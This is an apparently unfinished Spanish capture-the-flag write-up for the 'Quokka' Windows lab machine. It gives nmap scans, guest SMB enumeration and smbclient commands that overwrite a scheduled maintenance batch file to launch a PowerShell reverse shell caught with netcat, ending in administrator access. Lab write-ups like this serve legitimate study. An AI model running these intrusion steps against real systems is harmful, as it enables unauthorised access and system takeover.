```
# Write-up: Quokka - TheHackersLabs

![Logo de Quokka](tu_imagen_de_portada.png)

## 1. Resumen Ejecutivo
| Característica | Detalle |
| :--- | :--- |
| **Objetivo** | Quokka |
| **OS** | Windows Server 2016 Datacenter |
| **Dificultad** | Fácil |
| **Vectores Clave** | SMB Guest Access, Insecure File Permissions, Scheduled Tasks |

---

## 2. Fase de Reconocimiento (Recon)

### Descubrimiento de Host
Se realizó un escaneo ARP en la red local para identificar la IP del objetivo dentro del segmento `192.168.1.0/24`.

```bash
sudo nmap -sn 192.168.1.0/24

```

> **Nota:** Se identificó la IP `192.168.1.171` gracias al OUI de la MAC asociado a Oracle VirtualBox.

### Escaneo de Puertos

Ejecución de un escaneo SYN agresivo para identificar servicios abiertos:

Bash

```
sudo nmap -sS -p- --open --min-rate 5000 -n -Pn 192.168.1.171

```

`[INSERTAR CAPTURA DE NMAP INICIAL]`

* * * * *

3\. Fase de Enumeración
-----------------------

### Identificación de Servicios y Versiones

Se profundizaron los servicios clave descubiertos (`80`, `445`, `5985`):

Bash

```
sudo nmap -sCV -p 80,135,139,445,5985 192.168.1.171

```

**Hallazgos principales:**

-   **SMB (445):** Permite acceso como `guest`. Firma de mensajes (Signing) desactivada.

-   **HTTP (80):** Servidor IIS 10.0.

### Enumeración de SMB

Uso de `NetExec` para listar recursos compartidos accesibles sin credenciales:

Bash

```
nxc smb 192.168.1.171 -u 'guest' -p '' --shares

```

`[INSERTAR CAPTURA DE NXC SHARES]`

> **Vulnerabilidad detectada:** El recurso compartido `Compartido` permite permisos de **READ, WRITE** para usuarios invitados.

* * * * *

4\. Fase de Explotación (Intrusión)
-----------------------------------

### Análisis del Vector de Ejecución

Al inspeccionar el contenido del recurso compartido, se localizó un script de mantenimiento:

Bash

```
smbclient -U 'guest%' //192.168.1.171/Compartido -c 'cd Proyectos/Quokka/Código; get mantenimiento.bat'

```

El script `mantenimiento.bat` contenía una instrucción de descarga y ejecución (IEX) que se activa cada minuto mediante una tarea programada.

### Ejecución del Secuestro (Hijacking)

Se procedió a crear un **Payload** de PowerShell (`rev.ps1`) y un script de reemplazo (`exploit.bat`).

1.  **Preparación del Listener:** `nc -lvnp 443`

2.  **Servidor de Carga:** `python3 -m http.server 8080`

3.  **Suplantación del Binario:**

Bash

```
smbclient -U 'guest%' //192.168.1.171/Compartido -c 'cd Proyectos/Quokka/Código; put exploit.bat mantenimiento.bat'

```

`[INSERTAR CAPTURA DE NETCAT RECIBIENDO LA SHELL]`

* * * * *

5\. Post-Explotación
--------------------

Al obtener la shell, se confirmó el acceso como administrador del sistema:

PowerShell

```
whoami
# win-vru3gg3dplj\administrador

```

### Flags Obtenidas

-   **User Flag:** `9OWi...`

-   **Root Flag:** `j9eC...`

`[INSERTAR CAPTURA DE AMBAS FLAGS]`
